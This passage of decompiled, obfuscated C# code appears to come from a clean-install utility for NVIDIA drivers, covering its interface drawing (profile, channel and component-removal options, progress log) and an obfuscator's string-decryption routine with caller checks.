		try
		{
			_0005_2007_200B._0008(_0008, _000E_2004, font3, solidBrush7, rectangleF2.X + 10f, rectangleF2.Y + (rectangleF2.Height - _0005_2007_200B._0008(_0008, font3)) / 2f);
		}
		finally
		{
			((IDisposable)solidBrush7).Dispose();
		}
	}

	private void _0008(Graphics _0008, string _000E, float _0006, float _0003, int _0002)
	{
		SolidBrush solidBrush = new SolidBrush(_0006_0016._0008(_0006_0016.m__0002, _0002));
		try
		{
			_0005_2007_200B._0008(_0008, _000E.ToUpperInvariant(), _0006_2006_200B._0008(10.5f, (_000F_0010)500), solidBrush, _0006, _0003, 1.2f);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
	}

	private void _000E(Graphics _0008, int _000E, float _0006)
	{
		Font font = _0006_2006_200B._0008(14f, (_000F_0010)400);
		Font font2 = _0006_2006_200B._0008(12.5f, (_000F_0010)400);
		Rectangle rectangle = _0002_2006[1];
		this._0008(_0008, _0006_2007_2002._0008("Source", "Fonte do driver", "Fuente"), 24f, (float)(rectangle.Y - 20) + _0006, _000E);
		this._0008(_0008, rectangle, _0006, _000E, this._0008(1), this._0006(1), _0006_2007_2002._0008("Download the latest", "Baixar o mais recente", "Descargar el más reciente"), _0006_2007_2002._0008("auto", "auto", "auto"), font, font2);
		Rectangle rectangle2 = _0002_2006[2];
		string text = ((_0003_2001.Length > 0) ? Path.GetFileName(_0003_2001) : _0006_2007_2002._0008("browse…", "procurar…", "buscar…"));
		this._0008(_0008, rectangle2, _0006, _000E, this._0008(2), this._0006(2), _0006_2007_2002._0008("I already have the installer", "Já tenho o instalador", "Ya tengo el instalador"), text, font, font2);
		Rectangle rectangle3 = _0005_2006;
		Pen pen = new Pen(_0006_0016._0008(_0006_0016.m__0006, _000E));
		try
		{
			_0008.DrawLine(pen, 24f, (float)rectangle3.Y - (float)(44 - rectangle3.Height) / 2f + _0006, base.Width - 24, (float)rectangle3.Y - (float)(44 - rectangle3.Height) / 2f + _0006);
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
		SolidBrush solidBrush = new SolidBrush(_0006_0016._0008(_0006_0016.m__0002, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, _0006_2007_2002._0008("Channel", "Canal", "Canal"), font, solidBrush, 24f, (float)rectangle3.Y + _0006 + ((float)rectangle3.Height - _0005_2007_200B._0008(_0008, font)) / 2f);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
		this._0008(_0008, rectangle3, _0006, _000E, 1f, "Game Ready");
		Rectangle rectangle4 = _0002_2006[5];
		this._0008(_0008, _0006_2007_2002._0008("Profile", "Perfil", "Perfil"), 24f, (float)(rectangle4.Y - 20) + _0006, _000E);
		this._0008(_0008, rectangle4, _0006, _000E, this._0008(5), this._0006(5), _0006_2007_2002._0008("Safe", "Seguro", "Seguro"), _0006_2007_2002._0008("GeForce Experience, telemetry, updater and USB-C.", "GeForce Experience, telemetria, updater e USB-C.", "GeForce Experience, telemetría, updater y USB-C."));
		this._0008(_0008, _0002_2006[6], _0006, _000E, this._0008(6), this._0006(6), _0006_2007_2002._0008("Advanced", "Avançado", "Avanzado"), _0006_2007_2002._0008("Also nView, Shield, streaming, Ansel and telemetry hardening.", "Também nView, Shield, streaming, Ansel e hardening de telemetria.", "También nView, Shield, streaming, Ansel y hardening de telemetría."));
		Rectangle rectangle5 = _0002_2006[7];
		this._0008(_0008, _0006_2007_2002._0008("Also remove", "Remover também", "Eliminar también"), 24f, (float)(rectangle5.Y - 20) + _0006, _000E);
		string[] array = new string[3] { "DLSS (NGX)", "PhysX", "HD Audio" };
		for (int i = 0; i < 3; i++)
		{
			this._000E(_0008, _0002_2006[7 + i], _0006, _000E, this._0008(7 + i), array[i]);
		}
		Rectangle rectangle6 = _0002_2006[13];
		Pen pen2 = new Pen(_0006_0016._0008(_0006_0016.m__0006, _000E));
		try
		{
			_0008.DrawLine(pen2, 24f, (float)rectangle6.Y + _0006, base.Width - 24, (float)rectangle6.Y + _0006);
		}
		finally
		{
			((IDisposable)pen2).Dispose();
		}
		Font font3 = _0006_2006_200B._0008(12.5f, (_000F_0010)400);
		SolidBrush solidBrush2 = new SolidBrush(_0006_0016._0008(_0006_0016.m__0002, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, _0006_2007_2002._0008("Installs automatically and deletes everything afterwards.", "Instala automaticamente e apaga tudo no fim.", "Instala automáticamente y borra todo al final."), font3, base.Width - 48, 0f), font3, solidBrush2, 24f, (float)rectangle6.Y + _0006 + ((float)rectangle6.Height - _0005_2007_200B._0008(_0008, font3)) / 2f);
		}
		finally
		{
			((IDisposable)solidBrush2).Dispose();
		}
	}

	private void _0008(Graphics _0008, Rectangle _000E, float _0006, int _0003, float _0002, float _0005, string _000F, string _0008_2001, Font _000E_2001, Font _0006_2001)
	{
		float num = (float)_000E.Y + _0006;
		if (_0005 > 0.003f)
		{
			using GraphicsPath path = _0005_2007_200B._0008(new RectangleF(_000E.X, num + 3f, _000E.Width, _000E.Height - 6), 6f);
			_0008.FillPath(this._0008(Color.FromArgb(30, 30, 30), (int)((float)_0003 * _0005)), path);
		}
		RectangleF rect = new RectangleF(24f, num + (float)(_000E.Height - 18) / 2f, 18f, 18f);
		_0008.DrawEllipse(this._0008(_0005_2007_200B._0008(_0006_0016.m__0005, _0006_0016._0008_2001, _0002), _0003, 1.5f), rect);
		if (_0002 > 0.002f)
		{
			float num2 = 9f * _0002;
			_0008.FillEllipse(this._0008(_0006_0016._0008_2001, (int)((float)_0003 * _0002)), rect.X + (18f - num2) / 2f, rect.Y + (18f - num2) / 2f, num2, num2);
		}
		_0005_2007_200B._0008(_0008, _000F, _000E_2001, this._0008(_0005_2007_200B._0008(_0006_0016.m__0002, _0006_0016.m__0003, _0002), _0003), 56f, num + ((float)_000E.Height - _0005_2007_200B._0008(_0008, _000E_2001)) / 2f);
		if (_0008_2001 != null)
		{
			float num3 = 56f + _0005_2007_200B._0008(_0008, _000F, _000E_2001);
			float num4 = (float)(base.Width - 24) - num3 - 16f;
			if (num4 > 40f)
			{
				string text = _0005_2007_200B._0008(_0008, _0008_2001, _0006_2001, num4, 0f);
				float num5 = _0005_2007_200B._0008(_0008, text, _0006_2001);
				_0005_2007_200B._0008(_0008, text, _0006_2001, this._0008(_0006_0016.m__0002, _0003), (float)(base.Width - 24) - num5, num + ((float)_000E.Height - _0005_2007_200B._0008(_0008, _0006_2001)) / 2f);
			}
		}
	}

	private void _0008(Graphics _0008, Rectangle _000E, float _0006, int _0003, float _0002, float _0005, string _000F, string _0008_2001)
	{
		float num = (float)_000E.Y + _0006;
		if (_0005 > 0.003f)
		{
			using GraphicsPath path = _0005_2007_200B._0008(new RectangleF(_000E.X, num + 2f, _000E.Width, _000E.Height - 4), 6f);
			_0008.FillPath(this._0008(Color.FromArgb(30, 30, 30), (int)((float)_0003 * _0005)), path);
		}
		RectangleF rect = new RectangleF(24f, num + 12f, 18f, 18f);
		_0008.DrawEllipse(this._0008(_0005_2007_200B._0008(_0006_0016.m__0005, _0006_0016._0008_2001, _0002), _0003, 1.5f), rect);
		if (_0002 > 0.002f)
		{
			float num2 = 9f * _0002;
			_0008.FillEllipse(this._0008(_0006_0016._0008_2001, (int)((float)_0003 * _0002)), rect.X + (18f - num2) / 2f, rect.Y + (18f - num2) / 2f, num2, num2);
		}
		_0005_2007_200B._0008(_0008, _000F, _0006_2006_200B._0008(14f, (_000F_0010)400), this._0008(_0005_2007_200B._0008(_0006_0016.m__0002, _0006_0016.m__0003, _0002), _0003), 56f, num + 7f);
		Font font = _0006_2006_200B._0008(12.5f, (_000F_0010)400);
		_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, _0008_2001, font, _000E.Width - 70, 0f), font, this._0008(_0006_0016.m__0002, _0003), 56f, num + 27f);
	}

	private void _0008(Graphics _0008, Rectangle _000E, float _0006, int _0003, float _0002, string _0005)
	{
		RectangleF rectangleF = new RectangleF(_000E.X, (float)_000E.Y + _0006, _000E.Width, _000E.Height);
		if (_0002 > 0.002f)
		{
			using GraphicsPath path = _0005_2007_200B._0008(rectangleF, 4f);
			_0008.FillPath(this._0008(Color.FromArgb(28, 28, 28), (int)((float)_0003 * _0002)), path);
		}
		using (GraphicsPath path2 = _0005_2007_200B._0008(rectangleF, 4f))
		{
			_0008.DrawPath(this._0008(_0005_2007_200B._0008(_0006_0016.m__0006, _0006_0016.m__000E, _0002), _0003, 1f), path2);
		}
		Font font = _0006_2006_200B._0008(12.5f, (_000F_0010)400);
		float num = _0005_2007_200B._0008(_0008, _0005, font);
		_0005_2007_200B._0008(_0008, _0005, font, this._0008(_0005_2007_200B._0008(_0006_0016.m__0002, _0006_0016.m__0003, _0002), _0003), rectangleF.X + (rectangleF.Width - num) / 2f, rectangleF.Y + (rectangleF.Height - _0005_2007_200B._0008(_0008, font)) / 2f);
	}

	private void _000E(Graphics _0008, Rectangle _000E, float _0006, int _0003, float _0002, string _0005)
	{
		RectangleF rectangleF = new RectangleF(_000E.X, (float)_000E.Y + _0006, _000E.Width, _000E.Height);
		using (GraphicsPath path = _0005_2007_200B._0008(rectangleF, 4f))
		{
			_0008.DrawPath(this._0008(_0005_2007_200B._0008(_0006_0016.m__0006, _0006_0016.m__000E, _0002), _0003, 1f), path);
		}
		this._0008(_0008, new RectangleF(rectangleF.X + 9f, rectangleF.Y + (rectangleF.Height - 15f) / 2f, 15f, 15f), _0002, _0003);
		Font font = _0006_2006_200B._0008(12.5f, (_000F_0010)400);
		_0005_2007_200B._0008(_0008, _0005, font, this._0008(_0005_2007_200B._0008(_0006_0016.m__0002, _0006_0016.m__0003, _0002), _0003), rectangleF.X + 31f, rectangleF.Y + (rectangleF.Height - _0005_2007_200B._0008(_0008, font)) / 2f);
	}

	private void _0008(Graphics _0008, Rectangle _000E, float _0006, int _0003, float _0002, float _0005, string _000F, Font _0008_2001)
	{
		float num = (float)_000E.Y + _0006;
		if (_0005 > 0.003f)
		{
			using GraphicsPath path = _0005_2007_200B._0008(new RectangleF(_000E.X, num + 3f, _000E.Width, _000E.Height - 6), 6f);
			_0008.FillPath(this._0008(Color.FromArgb(30, 30, 30), (int)((float)_0003 * _0005)), path);
		}
		this._0008(_0008, new RectangleF(24f, num + (float)(_000E.Height - 18) / 2f, 18f, 18f), _0002, _0003);
		_0005_2007_200B._0008(_0008, _000F, _0008_2001, this._0008(_0005_2007_200B._0008(_0006_0016.m__0002, _0006_0016.m__0003, _0002), _0003), 56f, num + ((float)_000E.Height - _0005_2007_200B._0008(_0008, _0008_2001)) / 2f);
	}

	private void _0008(Graphics _0008, RectangleF _000E, float _0006, int _0003)
	{
		if (_0006 < 0.999f)
		{
			using GraphicsPath path = _0005_2007_200B._0008(_000E, 4f);
			_0008.DrawPath(this._0008(_0006_0016.m__0005, (int)((float)_0003 * (1f - _0006 * 0.85f)), 1.5f), path);
		}
		if (_0006 <= 0.002f)
		{
			return;
		}
		RectangleF rectangleF = _000E;
		float num = (1f - _0006) * (_000E.Width * 0.42f);
		rectangleF.Inflate(0f - num, 0f - num);
		if (!(rectangleF.Width <= 0.5f) && !(rectangleF.Height <= 0.5f))
		{
			using (GraphicsPath path2 = _0005_2007_200B._0008(rectangleF, 4f))
			{
				_0008.FillPath(this._0008(_0008_2001, (int)((float)_0003 * _0006)), path2);
			}
			if (!(_0006 <= 0.45f))
			{
				float num2 = (_0006 - 0.45f) / 0.55f;
				Pen pen = this._0008(_0006_0016._0008, (int)((float)_0003 * num2), 2.1f * (_000E.Width / 18f));
				pen.StartCap = LineCap.Round;
				pen.EndCap = LineCap.Round;
				pen.LineJoin = LineJoin.Round;
				float num3 = _000E.Width / 18f;
				_000F_2003[0] = new PointF(_000E.X + 4.4f * num3, _000E.Y + 9.2f * num3);
				_000F_2003[1] = new PointF(_000E.X + 7.5f * num3, _000E.Y + 12.3f * num3);
				_000F_2003[2] = new PointF(_000E.X + 13.6f * num3, _000E.Y + 5.9f * num3);
				_0008.DrawLines(pen, _000F_2003);
			}
		}
	}

	private static string[] _0008()
	{
		string[] array = new string[6];
		for (int i = 0; i < array.Length; i++)
		{
			array[i] = _000E_2002_200B._0008(i);
		}
		return array;
	}

	private void _0006(Graphics _0008, int _000E, float _0006)
	{
		Font font = _0006_2006_200B._0008(13.5f, (_000F_0010)400);
		Font font2 = _0006_2006_200B._000E(11.5f, (_000F_0010)400);
		float num = 176f + _0006;
		for (int i = 0; i < 6; i++)
		{
			bool num2 = _000E_200A[i] > 0.02f;
			bool flag = !_0006_200A[i] && i == _0003_200A;
			Color color = (num2 ? _0006_0016.m__0003 : (flag ? _0006_0016.m__0003 : _0006_0016.m__0002));
			float num3 = 32f;
			float num4 = num + 17f;
			if (num2)
			{
				float num5 = _000E_200A[i];
				Pen pen = new Pen(_0006_0016._0008(_000E_2008 ? _0006_2002 : _000E_2002, (int)((float)_000E * num5)), 2.2f);
				try
				{
					pen.StartCap = LineCap.Round;
					pen.EndCap = LineCap.Round;
					pen.LineJoin = LineJoin.Round;
					float num6 = 0.6f + 0.4f * num5;
					_0008.DrawLines(pen, new PointF[3]
					{
						new PointF(num3 - 4.5f * num6, num4 + 0.2f * num6),
						new PointF(num3 - 1.2f * num6, num4 + 3.6f * num6),
						new PointF(num3 + 5f * num6, num4 - 3.6f * num6)
					});
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
			else if (flag)
			{
				float num7 = 0.45f + 0.55f * (float)((Math.Sin((double)_0008_2006 * 4.2) + 1.0) / 2.0);
				SolidBrush solidBrush = new SolidBrush(_0006_0016._0008(_0006_0016.m__0003, (int)((float)_000E * num7)));
				try
				{
					_0008.FillEllipse(solidBrush, num3 - 3.5f, num4 - 3.5f, 7f, 7f);
				}
				finally
				{
					((IDisposable)solidBrush).Dispose();
				}
			}
			else
			{
				SolidBrush solidBrush2 = new SolidBrush(_0006_0016._0008(Color.FromArgb(52, 52, 52), _000E));
				try
				{
					_0008.FillEllipse(solidBrush2, num3 - 2.5f, num4 - 2.5f, 5f, 5f);
				}
				finally
				{
					((IDisposable)solidBrush2).Dispose();
				}
			}
			SolidBrush solidBrush3 = new SolidBrush(_0006_0016._0008(color, _000E));
			try
			{
				_0005_2007_200B._0008(_0008, _0008_2002[i], font, solidBrush3, 50f, num + (34f - _0005_2007_200B._0008(_0008, font)) / 2f);
			}
			finally
			{
				((IDisposable)solidBrush3).Dispose();
			}
			if (flag && _0005_200A.Length > 0)
			{
				float num8 = _0005_2007_200B._0008(_0008, _0005_200A, font2);
				SolidBrush solidBrush4 = new SolidBrush(_0006_0016._0008(_0006_0016.m__0002, _000E));
				try
				{
					_0005_2007_200B._0008(_0008, _0005_200A, font2, solidBrush4, (float)(base.Width - 24) - num8, num + (34f - _0005_2007_200B._0008(_0008, font2)) / 2f);
				}
				finally
				{
					((IDisposable)solidBrush4).Dispose();
				}
			}
			num += 34f;
		}
		float num9 = num + 10f;
		RectangleF rectangleF = new RectangleF(24f, num9, base.Width - 48, 3f);
		using (GraphicsPath path = _0005_2007_200B._0008(rectangleF, 2f))
		{
			SolidBrush solidBrush5 = new SolidBrush(_0006_0016._0008(Color.FromArgb(28, 28, 28), _000E));
			try
			{
				_0008.FillPath(solidBrush5, path);
			}
			finally
			{
				((IDisposable)solidBrush5).Dispose();
			}
		}
		if (_0002_200A >= 0.0)
		{
			float num10 = rectangleF.Width * Math.Max(0f, Math.Min(1f, _000F_200A));
			if (!(num10 > 1f))
			{
				return;
			}
			using GraphicsPath path2 = _0005_2007_200B._0008(new RectangleF(rectangleF.X, rectangleF.Y, num10, rectangleF.Height), 2f);
			SolidBrush solidBrush6 = new SolidBrush(_0006_0016._0008(_0008_2001, _000E));
			try
			{
				_0008.FillPath(solidBrush6, path2);
				return;
			}
			finally
			{
				((IDisposable)solidBrush6).Dispose();
			}
		}
		if (_000F_2001 != (_0003)1)
		{
			return;
		}
		float num11 = rectangleF.Width * 0.28f;
		float num12 = (float)((double)_0008_2006 * 0.55 % 1.0);
		float num13 = rectangleF.X - num11 + (rectangleF.Width + num11) * num12;
		float num14 = Math.Max(rectangleF.X, num13);
		float num15 = Math.Min(rectangleF.Right, num13 + num11);
		if (!(num15 > num14))
		{
			return;
		}
		using GraphicsPath path3 = _0005_2007_200B._0008(new RectangleF(num14, rectangleF.Y, num15 - num14, rectangleF.Height), 2f);
		SolidBrush solidBrush7 = new SolidBrush(_0006_0016._0008(_0008_2001, (int)((float)_000E * 0.75f)));
		try
		{
			_0008.FillPath(solidBrush7, path3);
		}
		finally
		{
			((IDisposable)solidBrush7).Dispose();
		}
	}

	private void _0003(Graphics _0008, int _000E, float _0006)
	{
		int num = 432;
		int num2 = base.Height - 84;
		RectangleF rectangleF = new RectangleF(24f, (float)num + _0006, base.Width - 48, num2 - num);
		using (GraphicsPath path = _0005_2007_200B._0008(rectangleF, 4f))
		{
			_0008.FillPath(this._0008(_0006_0016.m__000F, _000E), path);
			_0008.DrawPath(this._0008(_0006_0016.m__0006, _000E, 1f), path);
		}
		Font font = _0006_2006_200B._000E(11.5f, (_000F_0010)400);
		float num3 = _0005_2007_200B._0008(_0008, font) + 3f;
		int num4 = (int)((rectangleF.Height - 16f) / num3);
		if (_0005_2002 || _000F_2002 != rectangleF.Width)
		{
			_000F_2002 = rectangleF.Width;
			_0005_2002 = false;
			_0003_2002.Clear();
			_0002_2002.Clear();
			for (int i = 0; i < _0006_2004.Count; i++)
			{
				string text = _0006_2004[i];
				_0003_2002.Add(_0005_2007_200B._0008(_0008, text, font, rectangleF.Width - 20f, 0f));
				Color item = ((text.IndexOf("[OK]", StringComparison.Ordinal) < 0) ? ((text.IndexOf("[X]", StringComparison.Ordinal) < 0) ? ((text.IndexOf("[!]", StringComparison.Ordinal) < 0) ? ((i == _0006_2004.Count - 1) ? _0006_0016.m__0003 : _0006_0016.m__0002) : Color.FromArgb(206, 176, 106)) : _0006_2002) : _000E_2002);
				_0002_2002.Add(item);
			}
		}
		int num5 = Math.Max(0, _0003_2002.Count - num4);
		Region clip = _0008.Clip;
		_0008.SetClip(rectangleF);
		for (int j = num5; j < _0003_2002.Count; j++)
		{
			_0005_2007_200B._0008(_0008, _0003_2002[j], font, this._0008(_0002_2002[j], _000E), rectangleF.X + 10f, rectangleF.Y + 8f + (float)(j - num5) * num3);
		}
		_0008.Clip = clip;
		clip.Dispose();
	}

	private void _0002(Graphics _0008, int _000E, float _0006)
	{
		float num = (float)(base.Height - 70) + _0006;
		Pen pen = new Pen(_0006_0016._0008(_0006_0016.m__000E, _000E));
		try
		{
			_0008.DrawLine(pen, 24f, num, base.Width - 24, num);
		}
		finally
		{
			((IDisposable)pen).Dispose();
		}
		string text = ((_000F_2001 == (_0003)1) ? _0006_2007_2002._0008("Running… do not turn off the PC.", "Rodando… não desligue o PC.", "Ejecutando… no apagues el PC.") : ((_000F_2001 != (_0003)2) ? _0006_2007_2002._0008("Will install the driver. Restart afterwards.", "Vai instalar o driver. Reinicie depois.", "Instalará el driver. Reinicia después.") : ((_0003_2004 == 0) ? _0006_2007_2002._0008("Finished. Restart to apply.", "Concluído. Reinicie para aplicar.", "Terminado. Reinicia para aplicar.") : _0006_2007_2002._0008("Finished with errors — check the log.", "Terminou com erros — veja o log.", "Terminó con errores — revisa el log."))));
		SolidBrush solidBrush = new SolidBrush(_0006_0016._0008(_0006_0016.m__0002, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, text, _0006_2006_200B._0008(12f, (_000F_0010)400), solidBrush, 24f, num + 26f);
		}
		finally
		{
			((IDisposable)solidBrush).Dispose();
		}
		Rectangle rectangle = _0002_2006[12];
		RectangleF rectangleF = new RectangleF(rectangle.X, (float)rectangle.Y + _0006, rectangle.Width, rectangle.Height);
		string text2 = ((_000F_2001 == (_0003)1) ? _0006_2007_2002._0008("Cancel", "Cancelar", "Cancelar") : ((_000F_2001 != (_0003)2) ? _0006_2007_2002._0008("Install clean", "Instalar limpo", "Instalar limpio") : _0006_2007_2002._0008("Close", "Fechar", "Cerrar")));
		bool flag = _000F_2001 == (_0003)1;
		Color color = (flag ? Color.FromArgb(0, 0, 0, 0) : _0008_2001);
		Color color2 = (flag ? _0006_0016.m__0003 : _000E_2001);
		using (GraphicsPath path = _0005_2007_200B._0008(rectangleF, 4f))
		{
			if (!flag)
			{
				SolidBrush solidBrush2 = new SolidBrush(_0006_0016._0008(color, _000E));
				try
				{
					_0008.FillPath(solidBrush2, path);
				}
				finally
				{
					((IDisposable)solidBrush2).Dispose();
				}
			}
			else
			{
				Pen pen2 = new Pen(_0006_0016._0008(_0006_0016.m__000E, _000E));
				try
				{
					_0008.DrawPath(pen2, path);
				}
				finally
				{
					((IDisposable)pen2).Dispose();
				}
			}
		}
		Font font = _0006_2006_200B._0008(12.5f, (_000F_0010)500);
		float num2 = _0005_2007_200B._0008(_0008, text2, font);
		SolidBrush solidBrush3 = new SolidBrush(_0006_0016._0008(color2, _000E));
		try
		{
			_0005_2007_200B._0008(_0008, text2, font, solidBrush3, rectangleF.X + (rectangleF.Width - num2) / 2f, rectangleF.Y + (rectangleF.Height - _0005_2007_200B._0008(_0008, font)) / 2f);
		}
		finally
		{
			((IDisposable)solidBrush3).Dispose();
		}
	}

	protected override void Dispose(bool _0008)
	{
		if (_0008)
		{
			try
			{
				if (_0003_2006 != null)
				{
					_0003_2006.Cancel();
					_0003_2006.Dispose();
					_0003_2006 = null;
				}
			}
			catch
			{
			}
			if (_0005_2004 != null)
			{
				_0005_2004.Dispose();
				_0005_2004 = null;
			}
			if (_0002_2004 != null)
			{
				_0002_2004.Dispose();
			}
			if (_000F_2008 != null)
			{
				_000F_2008.Dispose();
			}
			if (_0008_2003 != null)
			{
				_0008_2003.Dispose();
			}
		}
		base.Dispose(_0008);
	}
}
internal static class _0006_001A
{
	private enum _0008
	{

	}

	private sealed class _000E
	{
		private Stream m__0008;

		private byte[] m__000E;

		public _000E(Stream _0008)
		{
			this.m__0008 = _0008;
			m__000E = new byte[4];
		}

		public Stream _0008()
		{
			return this.m__0008;
		}

		public short _0008()
		{
			_0008(2);
			return (short)(m__000E[0] | (m__000E[1] << 8));
		}

		public int _0008()
		{
			_0008(4);
			return m__000E[0] | (m__000E[1] << 8) | (m__000E[2] << 16) | (m__000E[3] << 24);
		}

		private static void _0008()
		{
			throw new EndOfStreamException();
		}

		private void _0008(int _0008)
		{
			int num = 0;
			int num2 = 0;
			if (_0008 == 1)
			{
				num2 = this.m__0008.ReadByte();
				if (num2 == -1)
				{
					_0006_001A._000E._0008();
				}
				m__000E[0] = (byte)num2;
				return;
			}
			do
			{
				num2 = this.m__0008.Read(m__000E, num, _0008 - num);
				if (num2 == 0)
				{
					_0006_001A._000E._0008();
				}
				num += num2;
			}
			while (num < _0008);
		}

		public void _0008()
		{
			Stream stream = this.m__0008;
			this.m__0008 = null;
			stream?.Close();
			m__000E = null;
		}

		public byte[] _0008(int _0008)
		{
			if (_0008 < 0)
			{
				throw new ArgumentOutOfRangeException();
			}
			byte[] array = new byte[_0008];
			int num = 0;
			do
			{
				int num2 = this.m__0008.Read(array, num, _0008);
				if (num2 == 0)
				{
					break;
				}
				num += num2;
				_0008 -= num2;
			}
			while (_0008 > 0);
			if (num != array.Length)
			{
				byte[] array2 = new byte[num];
				Buffer.BlockCopy(array, 0, array2, 0, num);
				array = array2;
			}
			return array;
		}
	}

	private static byte[] _0006;

	private static short _0003;

	private static int _0008_2001;

	private static int _0002;

	private static int _000F;

	private static _0008 _000E_2001;

	private static _000E m__000E;

	private static ConcurrentDictionary<int, string> m__0008;

	private static byte[] _0005;

	[MethodImpl(MethodImplOptions.NoInlining)]
	static _0006_001A()
	{
		int num = -1644666403;
		int num2 = 2037936939 - num;
		_0006_001A.m__0008 = new ConcurrentDictionary<int, string>();
		int num3 = 2;
		StackTrace stackTrace = new StackTrace(num3, fNeedFileInfo: false);
		num3 -= 2;
		StackFrame frame = stackTrace.GetFrame(num3);
		int num4 = num3;
		if (frame == null)
		{
			stackTrace = new StackTrace();
			num4 = 1;
			frame = stackTrace.GetFrame(num4);
		}
		int num5 = -(~(-(~(~(-(~(-(-(~(~((-1051466319 ^ num) - num2))))))))))) ^ ~(-(~(-(-(~(~(-(~(-(~(-1346506073 - num + num2)))))))))));
		MethodBase methodBase = frame?.GetMethod();
		if (frame != null)
		{
			num5 ^= ~(-(~(-(-(~(~(-(~(-1422028946 ^ num ^ num2)))))))));
		}
		Type type = methodBase?.DeclaringType;
		if (type == typeof(RuntimeMethodHandle))
		{
			num5 ^= 2037937746 - num - num2 + num3;
			_000E_2001 |= (_0008)4;
		}
		else if (type == null)
		{
			if (_0008(stackTrace, num4))
			{
				num5 ^= -(~(~(-(~(-(-(~(~(-(~((-1182273263 ^ num) + num2))))))))))) - num3;
				_000E_2001 |= (_0008)16;
			}
			else
			{
				num5 ^= ~(-(~(-(-(~(~(-(~((-1032331290 - num) ^ num2)))))))));
				_000E_2001 |= (_0008)1;
			}
		}
		else
		{
			num5 ^= -(~(-(~(-(~(~(-(~((0x4687D2B6 ^ num) - num2))))))))) - num3;
			_000E_2001 |= (_0008)16;
		}
		_0008_2001 += num5;
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	internal static string _0008(int _0008)
	{
		if (_0006_001A.m__0008.TryGetValue(_0008, out var value))
		{
			return value;
		}
		return _0006_001A._0008(_0008, _000E: true);
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	private static string _0008(int _0008, bool _000E)
	{
		int num = -1206630760;
		int num2 = -1291142182 ^ num;
		string value = null;
		byte[] array;
		int num19;
		int num20;
		int num21;
		int num23;
		byte[] array4;
		byte[] array3;
		int num22;
		while (true)
		{
			lock (_0006_001A.m__0008)
			{
				int num7;
				if (_0006_001A.m__000E == null)
				{
					Assembly executingAssembly = Assembly.GetExecutingAssembly();
					Assembly callingAssembly;
					try
					{
						callingAssembly = Assembly.GetCallingAssembly();
					}
					catch (PlatformNotSupportedException)
					{
						callingAssembly = executingAssembly;
					}
					_0002 |= -1391600680 - num + num2;
					StringBuilder stringBuilder = new StringBuilder();
					int num3 = (1929942699 + num) ^ num2;
					stringBuilder.Append((char)(num3 >> 16)).Append((char)num3);
					num3 = (-1827972130 ^ num) - num2;
					stringBuilder.Append((char)(num3 >> 16)).Append((char)num3);
					num3 = (-483318813 - num) ^ num2;
					stringBuilder.Append((char)num3).Append((char)(num3 >> 16));
					num3 = (-1393531813 ^ num) + num2;
					stringBuilder.Append((char)(num3 >> 16)).Append((char)num3);
					num3 = (-483515424 - num) ^ num2;
					stringBuilder.Append((char)(num3 >> 16)).Append((char)num3);
					num3 = 1930745520 + num - num2;
					stringBuilder.Append((char)num3).Append((char)(num3 >> 16));
					Stream manifestResourceStream = executingAssembly.GetManifestResourceStream(stringBuilder.ToString());
					int num4 = 2;
					StackTrace stackTrace = new StackTrace(num4, fNeedFileInfo: false);
					_0002 ^= ((0x4CF55A9C ^ num) + num2) | num4;
					num4 -= 2;
					StackFrame frame = stackTrace.GetFrame(num4);
					int num5 = num4;
					if (frame == null)
					{
						stackTrace = new StackTrace();
						num5 = 1;
						frame = stackTrace.GetFrame(num5);
					}
					MethodBase methodBase = frame?.GetMethod();
					_0002 ^= num4 + ((1393211178 + num) ^ num2);
					Type type = methodBase?.DeclaringType;
					if (frame == null)
					{
						_0002 ^= (0x4CF01DE9 ^ num) + num2;
					}
					bool flag = type == typeof(RuntimeMethodHandle);
					_0002 ^= (1393211210 + num) ^ num2;
					if (!flag)
					{
						flag = type == null;
						if (flag)
						{
							if (_0006_001A._0008(stackTrace, num5))
							{
								flag = false;
							}
							else
							{
								_0002 ^= -1392991767 - num + num2;
							}
						}
					}
					if (flag == (stackTrace != null))
					{
						_0002 ^= 32;
					}
					_0002 ^= (1393217552 + num - num2) | (num4 + 1);
					_0006_001A.m__000E = new _000E(manifestResourceStream);
					short num6 = (short)(_0006_001A.m__000E._0008() ^ (short)(-(~(-(~(~(-(~(-(~(-(~((-1020075919 - num) ^ num2)))))))))))));
					if (num6 == 0)
					{
						_0003 = (short)(_0006_001A.m__000E._0008() ^ (short)(-(~(~(-(~(-(~(-(-(~(~((0x4CF53CED ^ num) + num2)))))))))))));
					}
					else
					{
						_0006 = _0006_001A.m__000E._0008(num6);
					}
					callingAssembly = executingAssembly;
					AssemblyName assemblyName = _0006_001A._0008(callingAssembly);
					_0005 = _0006_001A._0008(assemblyName);
					num7 = _0008_2001;
					num7 ^= -948286418 + num - num2;
					_0008_2001 = 0;
					long num8 = _0002_2000_2009._0008();
					num7 ^= (int)num8;
					num7 ^= (-656142194 ^ num) + num2;
					int num9 = num7;
					int num10 = 0;
					int num11 = 0;
					int num12 = 0;
					int num13 = 0;
					global::_0002_2006_2007<int> obj = null;
					int num14 = 0;
					int num15 = 0;
					num11 = num9;
					num10 = num11 ^ (-1622876445 - num - num2);
					num13 = num10 * (-1291145353 ^ num ^ num2) % (-1365469373 - num + num2);
					num14 = 0;
					obj = null;
					num12 = 0;
					num15 = num13;
					num14 = -1291142225 ^ num ^ num2;
					obj = ((global::_000E_2006_2007<int>)new _0005_2006_2007._0006((1020050468 + num) | num2)
					{
						_0002 = num15
					}).GetEnumerator();
					try
					{
						while (((_0006_2006_2007)obj)._0006_2006_2007_2008_2006_2000_0008())
						{
							num12 = obj._0006_2006_2007_2008_2006_2000_0008();
							num13 ^= num12 - num14;
							num14 -= 3 + num13 >> 8;
						}
					}
					finally
					{
						obj?._0003_2006_2007_2008_2006_2000_0008();
					}
					int num16 = num13;
					num7 ^= -(~(-(~(~(-(-(~(-(~(~(578909980 - num - num2)))))))))));
					num7 = (_000F = num7 + num16);
					_0002 = (_0002 & ((1288485784 + num) | num2)) ^ (-1393204262 - num + num2);
